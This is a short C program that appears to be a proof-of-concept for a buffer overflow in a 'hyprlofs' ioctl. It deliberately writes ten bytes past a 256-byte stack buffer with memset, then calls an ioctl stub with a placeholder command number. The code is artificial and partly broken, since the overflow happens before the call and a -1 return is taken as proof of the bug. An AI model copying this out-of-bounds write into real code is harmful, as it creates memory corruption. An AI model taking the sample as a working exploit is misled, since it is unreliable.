#include <stdio.h>
#include <string.h>

#define MAX_PATH_LENGTH 256

struct hyprlofs_entry {
    char path[MAX_PATH_LENGTH];
};

int hyprlofs_ioctl(int fd, unsigned long cmd, struct hyprlofs_entry *entry);

int main() {
    struct hyprlofs_entry entry;
    // Simulating an attacker input
    memset(entry.path, 'A', sizeof(entry.path) + 10); // Overflow
    entry.path[sizeof(entry.path) - 1] = '\0'; // Null-terminate
    int result = hyprlofs_ioctl(0, 0x12345678, &entry);
    if (result == -1) {
        printf("Vulnerability triggered: buffer overflow detected.\n");
    }
    return 0;
}
